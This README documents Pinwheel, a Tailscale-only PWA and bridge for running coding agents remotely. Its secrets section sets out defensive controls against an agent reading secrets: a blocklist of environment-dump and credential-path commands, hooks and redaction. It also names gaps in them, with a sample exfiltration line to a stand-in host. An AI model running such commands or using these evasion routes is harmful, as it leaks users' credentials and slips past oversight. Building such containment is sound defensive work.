# Pinwheel
<img src="web/icon-192.png" width="96" align="right" alt="Pinwheel icon: three blades, terracotta, light grey and blue">

Coding agents from your phone, over Tailscale only. An installable PWA talking to a small bridge on your computer that drives **Claude Code**, **OpenCode** and **Google Antigravity** (the "harnesses"). Each blade of the pinwheel is one harness: terracotta = Claude Code, light grey = OpenCode, blue = Antigravity; the same colours mark sessions in the app.
(Formerly "Pinwheel". Internal names kept for compatibility: the `CR_*` environment variables, `~/.claude-remote`, the `crsecrets` MCP server, the LaunchAgent `com.claude-remote.bridge` and the app bundles in `app/`.)

## Harnesses
- **Claude Code** is driven natively (`claude -p --input-format stream-json …`), exactly as before.
- **OpenCode** (`opencode acp`) and **Antigravity** (`agy acp`) are driven over the [Agent Client Protocol](https://agentclientprotocol.com) by `bridge/acp-shim.mjs`, which the runner starts in place of `claude`. It translates ACP to Claude Code's stream-json and back (user message, text deltas, tool calls and results, permission prompts, slash commands, cancel), so the run machinery, replay after a bridge restart, approval cards, push notifications and every plugin hook work unchanged. Adding another ACP agent is one entry in `bridge/harnesses.mjs` (binary, how to pass the system prompt, how permission modes map onto its own modes, how to list models).
- **Session ids**: Claude Code's stay bare UUIDs; others are `<harness>:<id>` (e.g. `opencode:ses_…`, `antigravity:9e86…`). The id decides which harness a resumed chat uses. Old links and the coordinator's history cache keep working.
- **History**: Claude Code transcripts are read from `~/.claude/projects` as before; ACP harnesses are asked through the protocol itself (`session/list`, `session/load`; `bridge/acp-store.mjs`, cached), so no harness's storage format is parsed. One list shows every harness, with a coloured dot per session.
- **In the PWA**: the model sheet (the button under the composer) gets an **Agent** section when the computer has more than one harness; a new chat uses the chosen one, an existing chat stays with its own. Each harness has its own model list (from `opencode models` / `agy models`). Effort and `/btw` are Claude Code only and hidden elsewhere.
- **Permission modes** map onto each harness: OpenCode gets permission rules through `OPENCODE_CONFIG_CONTENT` (it runs everything without asking by default; "Ask for everything" makes it ask for edits, shell and fetches, "Accept edits" for shell and fetches) and its Plan mode; Antigravity gets `default` / `accept-edits` / `auto` / `plan`. "Bypass all" answers every prompt with allow in the shim.
- **System prompt** (attachments, plugins): Claude Code `--append-system-prompt`; OpenCode an `instructions` file in the run folder; Antigravity `_meta.antigravity.systemPrompt.append`.
- `CR_HARNESSES` (comma list, default all) limits what is offered; a harness whose binary is missing (`CLAUDE_BIN`, `OPENCODE_BIN`, `AGY_BIN`, default `/opt/homebrew/bin/…`) is left out. A Claude-only computer answers `info` exactly as before (no `harnesses` field).
- Not available outside Claude Code: `/btw`, effort, interactive question cards (the agent asks in text), subagent nesting.

## Run
First `npm ci` in this directory (one dependency: `ws`; `run-bridge.sh` does it for you if `node_modules` is missing).
- `./run-bridge.sh` — listens on the Mac's Tailscale IP (:7878) and prints the token (also in bridge/token.txt). (The PWA itself needs `--https`.)
- `./run-bridge.sh --https` — also runs `tailscale serve` (tailnet-only HTTPS, removed on exit). Required for the PWA to install and for mic/voice in the browser.
- bridge/folders.json controls the folder picker.

## PWA
Open `https://<mac>.<tailnet>.ts.net` in Safari, enter the token, Share → Add to Home Screen.
Over plain `http://100.x` it still works as a web app, but without install/service worker/speech.

## Removed: the iOS app
The SwiftUI iOS app (`ios/`) was deprecated and removed (Dec 2026); the PWA is the only client. It is still in git history (before the commit that removed it) if it is ever needed. The macOS menu-bar helpers in `app/` are unrelated and stay.

## Features
- Effort (low … max) + model + permission mode pickers.
- Permission prompts: tool approvals appear as Allow / Always allow / Deny cards (`--permission-prompt-tool stdio`).
- Voice: mic = dictation; waveform = hands-free voice mode (listen → send on silence → speak the reply → listen; permission prompts can be answered by voice: "allow", "always allow", "deny").

## Code blocks
The PWA renders fenced code blocks (``` or ~~~, also indented inside list items) as cards with a language label, a Copy button, and lightweight syntax highlighting (keywords/strings/numbers/comments; diff +/- lines). An unclosed fence while a reply is streaming renders as code right away. Inline `code` supports multi-backtick spans.

## Attachments
Runs started through the bridge get extra system-prompt context (`BRIDGE_PROMPT` in device.mjs; not added to normal CLI use) telling the agent it can attach files with a line like `[[attachment:/abs/path/file.mp4|Optional caption]]`.
The PWA renders these as cards: images inline, video/audio/PDF/text in a full-screen viewer, and a download button for everything. `POST /api/attachments` resolves paths (relative ones against the session cwd) into 24h HMAC-signed `/api/file` URLs, so media tags work without the token in the URL; the file route supports Range requests for video seeking. Only types on a safe inline list are shown inline; everything else downloads. Old transcripts re-resolve on open.

## Sessions survive disconnects
A run lives on the Mac, not in the phone connection. Locking the screen or switching apps only drops the stream; the run keeps going. Clients re-attach automatically (replaying what they missed, including pending approval prompts), and reopening a session that's still running re-attaches to it. Only the Stop button cancels a run. Finished runs stay replayable for 10 minutes.

## Security
Reachable only via Tailscale: bound to the Tailscale IP, peers outside 100.64.0.0/10 (and Tailscale's IPv6 range) get 403, loopback is allowed only in --https mode, and /api needs the bearer token.
Anyone on your tailnet with the token can run Claude (and shell commands) on the Mac. Use tailnet ACLs to restrict which devices reach this node.

## Secrets (passwords / API keys)
Claude can ask for a secret instead of you pasting it into chat. It calls the `request_secret` tool (an MCP server the bridge adds to PWA runs), your phone shows a private dialog (password field, "remember for this session"), and the value goes straight to the bridge. Claude never receives it; afterwards it is an **environment variable in every Bash command of that session** (e.g. `curl -H "Authorization: Bearer $GITHUB_TOKEN" …`). The 🔑 button in the chat header lists the session's secret names (never values) and lets you forget one. Only runs started by clients that declare the `secret` capability get any of this (the PWA does; other HTTP clients don't, so nothing changes for them).

Secrets are a plugin (see "Plugins and extensions"): `bridge/plugins/secrets.mjs` on the computer, `web/ext/secrets.mjs` in the PWA (the dialog, and "Session secrets" in the chat's 🧩 Extensions menu). How it is kept out of the model's reach (mechanics in `bridge/secrets.mjs` and `bridge/cr-secret.mjs`):
- **Storage**: split between the two halves. The computer keeps only the KEY (`~/.claude-remote/vault.key`, mode 0600, made on first use); the AES-256-GCM encrypted vault is stored by the coordinator half (coordinator plugin `vault`, `<data dir>/vault/`), which never sees a value. Standalone, that half is in the same process (data dir `CR_DATA_DIR`, default `~/.claude-remote/coordinator`); behind a coordinator it is reached over the device link. No OS keychain is used. Secrets saved while the coordinator is away stay in memory and are uploaded when it answers; the vault never uploads before it has read the coordinator's copy. A vault from an older version (`vault.enc`, key in the Keychain) is imported once and renamed `vault.enc.imported`. The coordinator keeps the previous version of each vault as `.prev`. Losing `vault.key` loses the secrets. Keyed by session id, so resuming a session brings its secrets back; "remember" unchecked = memory only. Never in `runs/*/log.jsonl`, the transcript, SSE events or bridge logs (the `/api/secret` body is not logged).
- **Injection**: a PreToolUse hook rewrites each Bash command to start with `__crs="$(node cr-secret.mjs prep <nonce>)"; eval …`. The command only carries a single-use 30 s nonce, minted only for a Bash call the bridge saw in the model's own output (same `tool_use_id` and exact command text), so the agent can't ask the bridge for values itself. The prefix is hidden on the approval card. There is no endpoint that returns a secret.
- **Redaction**: the prefix routes all stdout/stderr of the command through a filter (foreground: captured and filtered in an EXIT trap, so exit codes, `cd` and failures all work; background: live filter). Values are replaced with `[SECRET:NAME]`, including JSON/URL/base64/hex/reversed forms. A PostToolUse hook scrubs every other tool's result too (Read, Grep, MCP, background-task output), and the bridge scrubs events and transcript views again before they reach clients. `PostToolUseFailure` can't be rewritten by Claude Code, which is why Bash is filtered in-shell.
- **Blocking**: a PreToolUse hook denies the obvious ways to read a secret: `env`/`printenv`/`set`/`declare -p`/`export -p`, `/proc/*/environ`, `ps eww`, keychain and vault paths, `${NAME:0:3}`-style slicing, and piping a secret into `rev`/`fold`/`od`/`xxd`/`tr`/`cut`. Read/Edit of `~/.claude-remote` and the Keychain are denied by permission rules. Secret names like `PATH`, `LD_*`, `BASH_ENV` are refused.
- **Instructions**: a system-prompt section tells Claude how to request/use secrets and not to look at them, and `autoMode` (classifier) rules call secret disclosure a soft deny and explain the injected prefix.

Limits, honestly: the agent runs shell as you, so this is a strong deterrent, not a boundary. It cannot stop the agent from sending the value to a host of its choice (`curl evil.example -d "$KEY"`), from character-by-character tricks the blocklist doesn't know, or from reading a value it can legitimately make a program print in some novel encoding. Auto-mode's classifier and the approval cards are the check on that, so keep it on for sessions with secrets. Values under 4 characters aren't redacted. If the bridge is unreachable while a session holds secrets, tool calls fail closed (Bash is refused, outputs withheld) until it is back.
Side effects: once a session holds secrets its Bash commands are wrapped, so Claude Code offers no "Always allow" for them (and command-prefix allow rules such as `Bash(ls:*)` may not match, so expect more approval prompts in `default`/`acceptEdits`; unverified). A command killed with SIGKILL can leave its raw capture file in `~/.claude-remote/tmp` (0700, swept after 30 min; Read/Bash access to that path is blocked). The classifier's `soft_deny` list is sent as the CLI's current defaults plus one rule (the setting replaces rather than appends).
Restart the bridge to pick this up (`web/` changes need only a reload); existing runs keep working but only runs started afterwards have the tool.

**On OpenCode and Antigravity** (no Claude Code hooks: Antigravity's PostToolUse hook cannot see a tool's result, so it cannot scrub it) the plugin fails closed instead: the values never reach the agent's own tools. Its MCP server adds a third tool, `run_with_secrets` (command, cwd, timeout), which the bridge runs itself with the session's secrets in the environment, applies the same blocklist to, and returns with every value scrubbed (`[SECRET:NAME]`). It refuses to run anything while the session holds no secrets (it is never a general-purpose shell), and OpenCode gets an `ask` rule for every plugin MCP server outside auto modes (its MCP calls go through its `execute` code tool, which the default rules don't gate; Antigravity asks for MCP tools by itself). The same policy also reviews the harness's own permission prompts in a session holding secrets (e.g. an environment dump or a vault path is refused before you see it). What this cannot cover: a command run with `run_with_secrets` that writes a value to a file the agent later reads with its own tools, since only the Claude Code hooks scrub every tool's output.

## Plugins and extensions
Optional features are in-process ES modules (trusted like the bridge: no sandbox), in two halves that share one id:
- **Device plugin** `bridge/plugins/<id>.mjs`: default-exports `create(ctx) -> plugin`. It gets the core's live objects (`runs`, `emit`, paths) and can add CLI configuration for a run (settings, MCP servers, system prompt; merged across plugins), watch the CLI's output, filter events and transcript pages, add `info` fields and device ops, and run background work. The full hook list is at the top of `bridge/plugins/index.mjs`. `CR_PLUGINS` picks which load (comma-separated names, or absolute paths to modules elsewhere; default `secrets,push`, empty = none).
- **PWA extension** `web/ext/<id>.mjs`, listed in `web/ext/index.mjs` (and in `SHELL` in `sw.js`): default-exports `(host) -> extension`, with menu items for the chat's 🧩 Extensions menu, handlers for the plugin's events/prompts, and `available(info)`. The host API is described in `app.js` ("extensions").
- **Pairing**: the PWA announces the ids of the extensions it loaded (`extensions` in the chat params); a plugin is active for a run only if the client has its extension (it can show the plugin's UI), unless the plugin sets `clientUI: false`. Older clients are covered by `legacyCaps` (secrets: the old `caps: ['secret']`).
- Plugins are harness-agnostic: every run's lines look like Claude Code stream-json (the ACP shim translates), `runConfig`'s MCP servers and system prompt reach every harness, and only `settings` (Claude Code hooks, permission rules, autoMode) is limited to harnesses with `features.hooks`; `runConfig` gets `harness` and `features` to offer an alternative (as secrets does). `reviewPermission(run, tool, input)` can veto a prompt before the user sees it.
- **Coordinator plugins** `bridge/coordinator-plugins/<id>.mjs` (`CR_COORDINATOR_PLUGINS`, default `push-key,vault`): the same idea for the coordinator half. A plugin keeps per-account state in the coordinator's data dir, is told when a device connects (`onDeviceLink`, with a `call` to that device), offers `linkOps` that device plugins call through `ctx.coordinator.call(op, params)` (identity comes from the connection: `{ account, device }`; never from params), and `ops` the PWA can call over its WebSocket (no HTTP routes). Op names are `<plugin>.<op>`, so they cannot shadow device ops. Standalone, the device reaches the coordinator plugins by a function call (identity `local`/`local`); behind a coordinator it is the device link (a device without a link gets 503 and retries). Built in: `push-key` (owns the VAPID key, hands it to each device) and `vault` (stores the secrets plugin's encrypted vault). The hook list is at the top of `bridge/coordinator-plugins/index.mjs`.
- Tests: `node test/plugins.mjs`, `node test/vault.mjs`.

## Push notifications (Web Push)
The `push` plugin (`bridge/plugins/push.mjs` + `web/ext/push.mjs`) notifies your phone when a run needs you (a permission prompt, a question, a secret request) or has finished or failed, even when the app is closed. Tap a notification and it opens that chat.
- **Turn it on**: in a chat, tap 🧩 → 🔔 Notifications → Turn on. The dialog shows, for each computer, whether it notifies this phone. On iPhone/iPad this only works in the app installed with Share → Add to Home Screen (iOS 16.4+), not in a Safari tab.
- **Who sends**: every computer sends its own pushes, straight to the browser's push service (Apple, Google, Mozilla or Microsoft; no other endpoint is accepted). The coordinator is not involved, and no npm dependency is needed: VAPID signing and aes128gcm encryption (RFC 8291) are in `bridge/webpush.mjs`, built on `node:crypto`.
- **Several computers**: a browser subscription belongs to one VAPID key, so every computer has to use the same key. The coordinator owns it:
  - **Where it lives:** `CR_DATA_DIR/push-vapid.json` (mode 0600), created on first start. Set `CR_PUSH_VAPID_FILE` to keep it elsewhere, or to `off` to leave each computer with its own key.
  - **How computers get it:** the coordinator hands the key to each computer over the signed-in device link whenever the computer connects (device op `link.pushKey`). The coordinator refuses `link.*` ops from users.
  - **On each computer:** the key is saved in `~/.claude-remote/push-vapid.json`, so pushes still go out while the coordinator is away. Subscriptions made for an older key are dropped. A standalone bridge makes its own key.
  - **Registration:** whenever the app opens, and about every 5 minutes while it's visible, it registers its subscription with every computer that has the same key. A computer added later notifies without another tap.
  - **Subscriptions:** each computer keeps its own list in `~/.claude-remote/push-subs.json`. Ones the push service reports as gone (404/410) are dropped.
- **What is not notified**: the chat you have on screen (while visible, the app reports which chat that is every ~20 s), events replayed when a live run is adopted after a restart, and everything when there are no subscriptions. A notification carries only the folder name, the tool name or question, and the start of Claude's reply, taken after secret redaction. Raw tool input is never sent.
- `CR_PUSH_SUBJECT`: the VAPID contact (`sub` claim) the push services see. The default is a neutral `mailto:claude-remote@example.com`; set your own `mailto:` or `https:` URL if a service rejects the default (Apple answers 403 `BadJwtToken`).
- Tests: `node test/push.mjs` (checked against the RFC 8291 test vector; a fake push service decrypts each push and verifies the JWT; covers presence, expired subscriptions, and no re-push after a restart) and `node test/push-fed.mjs` (the coordinator's key reaches the device and replaces its own, users cannot call `link.*`, subscriptions made for an old key are dropped, and a device without the secrets plugin survives a coordinator restart).

## Reloading the bridge without killing sessions
Each chat run is hosted by a small detached `bridge/runner.mjs` process that owns the `claude` child and logs all its I/O to
`runs/<id>/log.jsonl` (socket: `runs/<id8>.sock`). Restart `server.mjs` freely (Ctrl-C / `kill` + `./run-bridge.sh`): on startup it
re-attaches to every live runner, replays the log (pending approvals included) and clients re-attach on their own.
- Edits to `server.mjs` / `web/` take effect on a bridge restart; edits to `runner.mjs` only affect runs started afterwards.
- Killing the bridge never stops a run. To stop one, use Stop in the app, or kill its runner (`pgrep -fl runner.mjs`).
- Finished runs linger ~15 min (runner) / 10 min (bridge) and then clean themselves up.

## Code layout (device / coordinator split)
`bridge/server.mjs` is the standalone entry point (same behaviour as the old single-file bridge: `run-bridge.sh`, token, Tailscale-IP bind, PWA). It wires two modules together in one process:
- `bridge/device.mjs` — the *device core*: runs/runners, sessions and transcripts, permission/question/secret prompts, the secrets vault + control socket, attachments and signed-link file serving. No HTTP, no auth.
- `bridge/coordinator.mjs` — the *coordinator core*: Tailscale peer check, bearer-token auth, the PWA, `/api/*` routing and SSE/JSON/file framing. It only talks to the device through its interface (`call`, `stream`, `file`; see the header of `device.mjs`).

`test/regress.mjs` is a differential test: it runs a reference server (`bridge/server.orig.mjs`, the pre-split single file; override with `REF_SERVER=`) and the current `server.mjs` against a fake `claude` (`test/fake-claude.mjs`) and compares every response. `node test/regress.mjs` must print IDENTICAL.

## Transports and modes
**The PWA talks WebSocket**: one multiplexed socket (`/ws`) for every API call and every chat stream, protocol in `web/rpc.mjs` (frames are listed in its header). It is `wss://` whenever the page is `https://` (the normal case via `tailscale serve`); a page opened over plain `http://` (e.g. the Tailscale IP) can only use `ws://`. The credential travels in the WebSocket subprotocol header (`cr.v1`, `cr.auth.<base64url token>`), never in the URL, and is checked before the connection is used; a wrong one is closed with code 4401. Upgrades need the same Tailscale peer as HTTP, and a browser `Origin` must match the `Host`.
Still plain HTTP, on purpose: the static PWA files, the WebSocket upgrade itself, and `/api/file` signed attachment links (an `<img>`/`<video>` tag cannot load from a socket). The old `/api/*` JSON + SSE routes are also still served for scripts and other tools (the iOS app that used them has been removed, so nothing in this repo needs them any more; they are kept for now because `test/regress.mjs` compares against them); they map onto the same operations (`route()` in `rpc.mjs`).

**Three ways to run it** (same code, different wiring):
- `server.mjs` (what `run-bridge.sh` starts): *standalone*. Device core and coordinator in one process, talking by plain function calls (no socket between them).
- `coordinator-main.mjs`: the network side only (PWA, HTTP/WebSocket API, user auth). It loads no device code and keeps no run state. Devices connect to `/device`, each with its own credential (see **Several devices** below); with none connected the API answers 503.
- `device-main.mjs`: the part on each computer. No UI, no listener: it dials `CR_COORDINATOR=wss://<coordinator>/device` with its own `CR_DEVICE_TOKEN` (label: `CR_DEVICE_NAME`, default the hostname), answers the coordinator's requests with the same protocol (files travel as binary frames with credit-based flow control), and reconnects with backoff. Runs keep going when the link drops; streams end and the PWA re-attaches from its last `seq`. `CR_CA_FILE` trusts an extra CA (private / self-signed coordinator certificate).

**wss is the default everywhere.** A plain `ws://` URL is refused by the client code unless explicitly allowed (`CR_INSECURE_WS=1` for the device; the PWA only uses `ws://` when its own page is `http://`). TLS is normally terminated by `tailscale serve` in front of the bridge; set `CR_TLS_CERT` + `CR_TLS_KEY` (PEM files) to terminate it in the process instead.

## Several devices
One coordinator serves any number of computers; the PWA gets a computer picker (next to the folder picker, shown once there is more than one) and every chat is bound to the computer it was started on. Switching computers on the home screen never disturbs a run going on another one.
- **Credentials are per device, and the token decides the identity.** `node bridge/devices-cli.mjs add <id> [display name]` writes `bridge/devices.json` (`CR_DEVICES_FILE`, mode 0600) and prints the `CR_DEVICE_TOKEN` to give that computer; `list`, `remove <id>` also exist. The coordinator re-reads the file when it changes: a new device can connect without a restart, and a removed one (or one whose token changed) is disconnected within seconds. A device cannot claim another's id. If a second connection arrives with a device's token (a leftover copy, or one token given to two computers) the older one is told close-code 4000 and does **not** reconnect (it logs why and stays idle; runs keep going), so two copies cannot flap against each other. `CR_DEVICE_TOKEN` on the coordinator still works as a single-device credential (id `main`). The coordinator's display name wins over the one the device announces.
- **Routing.** A request names its device: `device` in the params of a WebSocket request (the coordinator removes it before forwarding), `?device=<id>` or `X-CR-Device` over HTTP, `d=<id>` on `/api/file` links (the coordinator adds it to the URLs in an `attachments` reply when the request named a device; each device signs with its own key, so a link tagged with the wrong device is a 401). Naming none means the *default* device: `CR_DEFAULT_DEVICE` (set it whenever there is more than one computer), else the first device to connect after the coordinator started. The default never moves: while it is away, untagged requests get 503 `default device offline: <id>` rather than landing on another computer. That keeps plain HTTP clients and old links working unchanged, and responses for requests that name no device are byte-identical to before.
- **`GET /api/devices`** (op `devices`, answered by the coordinator itself): `{ devices: [{ id, name, connected, since? }], default }`. A configured device that is not connected is listed offline; requests to it get 503 `device offline: <id>`, an unknown id gets 404.
- The coordinator still keeps no state about runs: the client says which device a run is on, for every call (`c.dev` in the PWA). Starting a chat while its computer is away waits for it ("Waiting for …", about 15 s: enough for a coordinator restart) and then reports the error.
- Standalone mode is one device, `local`, through the same code path.
- Not built: a combined "all computers" session list, device status push (the picker refreshes with the home screen), tsidp login.

## Tests
- `node test/regress.mjs`: differential. The same scripted client session (161 checks) runs against the frozen pre-split server (`bridge/server.orig.mjs`) and five layouts: split server over HTTP, split server over wss, coordinator + device as two processes over wss driven through HTTP, and the same driven through WebSocket. Every response must be identical. `--variants=curws,fedws` picks some; `--cross` checks that runs started by the old / new server are adopted by the other.
- `node test/multidevice.mjs`: one coordinator and several real device processes (own HOME / runs / key / credential each): device list, session / run / prompt isolation, routing over WebSocket, HTTP query and header, signed-link rules (wrong or missing `d` = 401), the default device, one device dying while another streams, same-id replacement, credentials bound to ids, the live devices file, `devices-cli`. `node test/browser-multi.mjs` starts a coordinator + two devices for driving the PWA by hand (port 7995).
- `node test/transport.mjs`: what the reference cannot express: upgrade rejections (credential, origin, peer, path, plain `ws://`), size limits (a 20 MB frame; > 160 MB is cut off), malformed frames, disconnect + re-attach, reconnect, no device / device killed mid-run / coordinator restarted, bad device credentials, 25 MB files across the device hop with Range and aborted downloads.
- `node test/acp.mjs`: ACP harnesses against a fake ACP agent (`test/fake-acp.mjs`, standing in for OpenCode): prefixed session ids, permission round-trips (allow always / deny / bypass), resume with mode and model, OpenCode's permission rules, cancel, the merged session list and chat pages, commands, /btw refusal, a restarted bridge adopting a live ACP run, and secrets without hooks (run_with_secrets scrubbing, the policy vetoing a prompt). The other suites pin `CR_HARNESSES=claude`.
- The browser path: `node test/browser-server.mjs` starts a TLS bridge with the fake `claude` (add `CR_HARNESSES=claude,opencode,antigravity OPENCODE_BIN=$PWD/test/fake-acp.mjs AGY_BIN=$PWD/test/fake-acp.mjs` to see the harness UI); drive the PWA with `playwright-cli open https://127.0.0.1:7996/ --browser=chromium --config=test/browser.pw.json` (token `test`).


## Session history cache (coordinator in OIDC mode)

The coordinator keeps a cache of each device's session history, so listing sessions and simply reading a chat does not need the device
(and keeps working while the device is offline):

- **Device ops:** `status` (every session: `id`, `version`, `updatedAt`, `running`, `waiting`; stat only, `GET /api/status`), `sessionMeta`
  (`{ids}` -> title and working directory), a `watch` stream (snapshot, then deltas), and an opt-in `version` on `session` replies.
- **List:** built from the `watch` stream plus titles from `sessionMeta` (fetched once, and again whenever a session that is not running changes; a session with no title is asked once more per process). The device finds a title the way Claude Code does: agent name / custom title / AI title from the last 256 KB of the transcript, else the first prompt (scanned from the head, up to 16 MB, so a huge first message such as a pasted image cannot hide a session), else the session id prefix. A session in which nothing was said has none and is not listed. Running / waiting always come from the device.
- **Chat pages:** stored per (session, limit, before) with the session's `version`; served while the version the device last reported is
  unchanged, refetched on any change (never merged: tool results and subagent steps change earlier items). `chat` / `events` are live
  from the device and never cached; the legacy whole-transcript read is passed through.
- **Offline device:** last cached list, info and pages are served (no running flags); anything never read is the usual "device offline".
- **Storage:** one SQLite database per account, `CR_DATA_DIR/history/<account>.db` (`node:sqlite`, WAL, mode 0600; unencrypted: it contains
  your chats). Tables `device`, `session` (the persisted list) and `page` (cached pages), with a per-account byte budget `CR_CACHE_MAX_MB`
  (default 1024; least recently used pages go first). FTS5 is available for a future search. Accounts never share a database. The first
  version's per-device JSON files are deleted on start (it is only a cache). Needs Node 24 (the coordinator image uses it). A device without
  `watch` is passed through as before.

### One list of every computer, and search across all of them

- **`sessionsAll`** (`GET /api/allsessions`, params `only` = one computer, `cwd` = a folder (subfolders count), `q`, `max`): the sessions of every
  computer of the account in one list, each row tagged with `device` / `deviceName` (and `offline` when that computer is away). Up to 300 per
  computer, 500 in total (`total` says how many matched). The PWA's home screen is this list, narrowed by the two pills at the bottom (computer, folder; they also
  choose where a NEW chat starts, and "All" only widens the list). Without the history cache (token mode, standalone) it is assembled from each connected computer.
- **`search`** (`GET /api/search?q=&only=&cwd=&limit=`): full text over the messages of every session on every computer of the account (your
  prompts, Claude's replies and the tool calls; not tool output), grouped by session with the matching message index and a snippet
  (`‹match›`). Words are ANDed and the last one is a prefix; `"quoted phrases"` work; nothing a user types can be a syntax error.
- **The index** is SQLite FTS5 in the account's database. It is filled in the background from each computer's own (secret-masked) `session` pages:
  one session at a time, only sessions that are not running and have been quiet for 15 s, re-indexed whenever the session's version changes, and
  forgotten when the session is deleted. A computer that is offline stays searchable. `indexing: { done, total }` reports progress.
  It holds the text of EVERY session (not only the ones you opened) and is not subject to `CR_CACHE_MAX_MB`; one session contributes at most 2 MB.
